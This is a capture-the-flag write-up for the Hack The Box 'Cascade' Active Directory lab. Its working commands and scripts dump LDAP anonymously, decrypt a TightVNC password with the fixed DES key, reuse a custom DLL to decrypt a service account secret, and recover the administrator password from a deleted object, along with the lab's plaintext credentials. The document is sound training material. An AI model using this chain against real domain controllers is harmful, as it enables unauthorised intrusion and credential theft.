# HTB: Cascade

**Difficulty:** Medium
**OS:** Windows (Active Directory)
**IP:** 10.129.144.167
**Domain:** cascade.local
**DC Hostname:** CASC-DC1.cascade.local

## Synopsis

Cascade is a medium-difficulty Windows Domain Controller built around a
chain of leftover, badly-protected credentials rather than any single
exploit. A wide-open anonymous LDAP bind leaks the entire directory,
including a custom non-schema attribute holding a base64 password for a
low-privileged user. That foothold's SMB share access surfaces an
internal audit tool whose custom encryption DLL can be used against
itself to recover a service account's password, and that service
account's special AD Recycle Bin group membership exposes a deleted
("tombstoned") admin-equivalent account whose own leftover custom
attribute hands over the real Administrator's password.

## Recon

### Nmap

```bash
nmap -p- --min-rate=1000 -T4 -oN recon/nmap/full_tcp.txt 10.129.144.167
nmap -sC -sV -oN recon/nmap/common_tcp.txt 10.129.144.167
```

Classic Windows Server 2008 R2-era AD Domain Controller profile: DNS (53),
Kerberos (88), msrpc (135), netbios-ssn (139), LDAP (389, `cascade.local`),
SMB (445, signing required, SMBv1 disabled), LDAPS (636), Global Catalog
LDAP (3268/3269, plain and SSL), WinRM (5985), and a handful of high
ephemeral RPC ports. Hostname resolved to `CASC-DC1`.

```bash
echo "10.129.144.167 cascade.local CASC-DC1" | sudo tee -a /etc/hosts
```

## Foothold: anonymous LDAP bind leaks a plaintext-adjacent password

Both SMB null sessions and anonymous LDAP binds are enabled:

```bash
nxc smb 10.129.144.167 -u '' -p ''
ldapsearch -x -H ldap://10.129.144.167 -D '' -w '' -b "DC=cascade,DC=local"
```

The anonymous LDAP query dumps the **entire directory tree** — every
user, group, OU, GPO, and schema object. Buried in it is a custom,
non-standard attribute on Ryan Thompson's user object:

```
cascadeLegacyPwd: clk0bjVldmE=
```

Base64-decoding it gives a plaintext password — apparently a leftover
from a legacy password-migration process that was never cleaned up:

```bash
echo "clk0bjVldmE=" | base64 -d
# rY4n5eva
```

```bash
nxc smb 10.129.144.167 -u 'r.thompson' -p 'rY4n5eva'
# [+] cascade.local\r.thompson:rY4n5eva
```

## Enumeration as r.thompson

```bash
nxc smb 10.129.144.167 -u 'r.thompson' -p 'rY4n5eva' --shares
```

Of the available shares, `Data` (READ) is the one non-default, actionable
share — consistent with Ryan Thompson's sole group membership (`IT`).

```bash
bloodhound-python -u 'r.thompson' -p 'rY4n5eva' -d cascade.local -ns 10.129.144.167 -c all
smbclient //10.129.144.167/Data -U 'r.thompson%rY4n5eva'
```

Browsing `Data\IT` surfaces two leads:

1. **`Email Archives/Meeting_Notes_June_2018.html`** — internal meeting
   notes describing a temporary admin account used for a network
   migration: *"Username is TempAdmin (password is the same as the
   normal admin account password)."*
2. **`Logs/Ark AD Recycle Bin/ArkAdRecycleBin.log`** — a service account
   (`ArkSvc`) log showing `TempAdmin` was moved to the AD Recycle Bin
   (soft-deleted) on 8/12/2018.
3. **`Temp/s.smith/VNC Install.reg`** — a TightVNC registry export
   belonging to user `s.smith`.

## Lateral movement: VNC password reversal

TightVNC (and most VNC variants) store the connection password in the
registry encrypted with a **fixed, publicly-known DES key**, trivially
reversible:

```
"Password"=hex:6b,cf,2a,4b,6e,5a,ca,0f
```

```python
from Crypto.Cipher import DES

key = bytes([0x17, 0x52, 0x6B, 0x06, 0x23, 0x4E, 0x58, 0x07])

def reverse_bits(byte):
    return int('{:08b}'.format(byte)[::-1], 2)

deskey = bytes(reverse_bits(b) for b in key)
ciphertext = bytes([0x6b, 0xcf, 0x2a, 0x4b, 0x6e, 0x5a, 0xca, 0x0f])

cipher = DES.new(deskey, DES.MODE_ECB)
print(cipher.decrypt(ciphertext).rstrip(b'\x00').decode())
# sT333ve2
```

People reuse VNC passwords as their Windows login password, and that
held here:

```bash
nxc winrm 10.129.144.167 -u 's.smith' -p 'sT333ve2'
evil-winrm -i 10.129.144.167 -u 's.smith' -p 'sT333ve2'
```

`user.txt` captured from this shell.

## Privilege escalation: reversing the audit tool's own crypto

`whoami /all` as `s.smith` shows membership in `CASCADE\Audit Share` — a
group with no visible access as `r.thompson`. That share holds a custom
internal tool, not anything default:

```bash
smbclient //10.129.144.167/Audit$ -U 's.smith%sT333ve2'
# CascAudit.exe, CascCrypto.dll, RunAudit.bat, DB/Audit.db
```

`RunAudit.bat` shows the tool is invoked against the database directly:

```
CascAudit.exe "\\CASC-DC1\Audit$\DB\Audit.db"
```

Inside `Audit.db`, the `Ldap` table stores an encrypted service-account
credential the tool uses to authenticate to LDAP:

```sql
sqlite> SELECT * FROM Ldap;
1|ArkSvc|BQO5l5Kj9MdErXx6Q6AGOw==|cascade.local
```

Rather than reverse-engineering the crypto scheme from scratch, the
exact `CascCrypto.dll` that encrypted this value can be loaded and
called directly via .NET reflection, letting it decrypt its own output:

```powershell
$asm = [System.Reflection.Assembly]::LoadFile("C:\path\to\CascCrypto.dll")
$asm.GetTypes() | ForEach-Object { $_.FullName }
# CascCrypto.Crypto exposes a static DecryptString(EncryptedString, Key)
```

The DLL exposes its AES IV as a public constant (`DefaultIV`), but the
symmetric key itself is only referenced by the calling `CascAudit.exe`,
not the DLL. Static string extraction against the executable turns it
up directly (plain `strings` misses it — .NET string literals are
UTF-16LE, so the 16-bit-aware mode is needed):

```bash
strings -e l CascAudit.exe
# ...
# c4scadek3y654321
```

```powershell
$asm.GetType("CascCrypto.Crypto").InvokeMember(
    "DecryptString",
    [System.Reflection.BindingFlags]::InvokeMethod -bor [System.Reflection.BindingFlags]::Static -bor [System.Reflection.BindingFlags]::Public,
    $null, $null,
    @("BQO5l5Kj9MdErXx6Q6AGOw==","c4scadek3y654321")
)
# w3lc0meFr31nd
```

```bash
nxc smb 10.129.144.167 -u 'ArkSvc' -p 'w3lc0meFr31nd'
evil-winrm -i 10.129.144.167 -u 'ArkSvc' -p 'w3lc0meFr31nd'
```

## Root: AD Recycle Bin group and tombstone reanimation

`whoami /all` as `ArkSvc` shows membership in a custom group called
**`AD Recycle Bin`** — explaining why `ArkSvc` was the account in the
earlier audit log that soft-deleted `TempAdmin`. This group grants
visibility into AD's `Deleted Objects` container that neither the
anonymous bind nor `r.thompson` had:

```powershell
Import-Module ActiveDirectory
Get-ADObject -Filter 'samaccountname -eq "TempAdmin"' -IncludeDeletedObjects -Properties *
```

The tombstoned object still carries the same style of leftover custom
attribute seen on Ryan Thompson's live account earlier:

```
cascadeLegacyPwd : YmFDVDNyMWFOMDBkbGVz
```

```bash
echo "YmFDVDNyMWFOMDBkbGVz" | base64 -d
# baCT3r1aN00dles
```

Per the June 2018 meeting notes, `TempAdmin`'s password was deliberately
set to match the real Administrator account's password:

```bash
nxc smb 10.129.144.167 -u 'Administrator' -p 'baCT3r1aN00dles'
evil-winrm -i 10.129.144.167 -u 'Administrator' -p 'baCT3r1aN00dles'
```

`root.txt` captured from the Administrator's desktop.

## Summary of the chain

1. Anonymous LDAP bind → full directory dump → custom `cascadeLegacyPwd`
   attribute on r.thompson → base64-decoded password
2. r.thompson → `Data` share (IT folder) → meeting notes (TempAdmin clue)
   + audit log (ArkSvc/Recycle Bin clue) + VNC registry export
3. VNC password reversal (fixed DES key) → reused as s.smith's Windows
   password → WinRM → `user.txt`
4. s.smith's `Audit Share` membership → custom audit tool on `Audit$` →
   SQLite DB with ArkSvc's encrypted LDAP credential
5. Loaded the tool's own `CascCrypto.dll` via .NET reflection and called
   its `DecryptString` directly; recovered the hardcoded AES key from
   `CascAudit.exe` via 16-bit-aware `strings` → ArkSvc's password
6. ArkSvc's `AD Recycle Bin` group membership → tombstoned `TempAdmin`
   object → leftover `cascadeLegacyPwd` attribute → base64-decoded
   password, which mirrors the real Administrator's password →
   `root.txt`

## Lessons learned

- Anonymous LDAP binds left enabled on a DC are a full directory
  compromise on their own, not just a "stealthy user enum" trick —
  schema extensions and custom attributes go out with everything else.
- A home-grown encryption DLL doesn't need to be reverse-engineered
  from scratch if you can load the exact same assembly and call its own
  decrypt function — let the code decrypt itself.
- `strings` only catches single-byte ASCII by default; .NET string
  literals are UTF-16LE and need `-e l` (or equivalent) to surface at
  all.
- Deleting an AD object doesn't scrub its custom attributes — a
  tombstoned object in `CN=Deleted Objects` can still leak exactly the
  same kind of leftover credential as a live one, to anyone with rights
  to view it.
